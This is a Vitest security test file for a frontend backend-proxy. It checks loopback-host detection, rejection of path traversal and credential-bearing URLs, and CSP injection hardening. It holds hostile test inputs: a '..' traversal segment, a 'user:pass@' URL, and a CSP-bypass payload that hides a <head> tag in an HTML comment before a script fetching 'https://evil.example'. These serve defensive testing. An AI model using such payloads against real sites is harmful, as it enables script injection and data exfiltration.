import { describe, expect, it } from "vitest";

import { injectCsp } from "../components/artifacts/HtmlAppViewer";
import { buildBackendRequest, isLoopbackHost } from "./backend";

const baseConfig = {
  baseUrl: "http://127.0.0.1:8000",
  apiKey: "test-key",
  allowedOrigins: "https://api.example.com",
  defaultBaseUrl: "http://127.0.0.1:8000",
};

describe("frontend security invariants", () => {
  it("recognizes every IPv4/IPv6 loopback and unspecified host variant", () => {
    for (const host of [
      "localhost",
      "app.localhost",
      "localhost.",
      "127.0.0.1",
      "127.0.0.2",
      "127.255.255.254",
      "0.0.0.0",
      "0.1.2.3",
      "::1",
      "[::1]",
      "::",
      "0:0:0:0:0:0:0:1",
      "::ffff:127.0.0.1",
    ]) {
      expect(isLoopbackHost(host)).toBe(true);
    }
    for (const host of ["api.example.com", "8.8.8.8", "10.0.0.1", "vektor.ai"]) {
      expect(isLoopbackHost(host)).toBe(false);
    }
  });

  it("matches workflows/runs without being shadowed by workflows/:id", () => {
    expect(
      buildBackendRequest({ ...baseConfig, path: ["workflows", "runs"], method: "GET" }),
    ).toEqual({
      url: "http://127.0.0.1:8000/api/v1/workflows/runs",
      apiKey: "test-key",
    });
  });

  it("supports authenticated ops proxy endpoints and rejects traversal or invalid IDs", () => {
    const uuid = "0f0e4b2a-1111-2222-3333-444455556666";
    expect(
      buildBackendRequest({
        ...baseConfig,
        path: ["inbox", "sessions", uuid, "messages", uuid, "promote-kb"],
        method: "POST",
      }),
    ).toEqual({
      url: `http://127.0.0.1:8000/api/v1/inbox/sessions/${uuid}/messages/${uuid}/promote-kb`,
      apiKey: "test-key",
    });
    expect(
      buildBackendRequest({
        ...baseConfig,
        path: ["inbox", "sessions", "..", "reply"],
        method: "POST",
      }),
    ).toHaveProperty("error");
    expect(
      buildBackendRequest({
        ...baseConfig,
        path: ["chat"],
        method: "POST",
        baseUrl: "https://user:pass@api.example.com",
      }),
    ).toHaveProperty("error");
  });

  it("cannot bypass HtmlAppViewer CSP injection via HTML comments containing <head>", () => {
    const attack = "<!-- <head> --><script>fetch('https://evil.example')</script>";
    const hardened = injectCsp(attack);
    expect(hardened).toContain('http-equiv="Content-Security-Policy"');
    expect(hardened).not.toContain("<!--");
    const cspIdx = hardened.indexOf('http-equiv="Content-Security-Policy"');
    const scriptIdx = hardened.indexOf("<script>");
    expect(cspIdx).toBeGreaterThan(-1);
    expect(cspIdx).toBeLessThan(scriptIdx);
  });
});
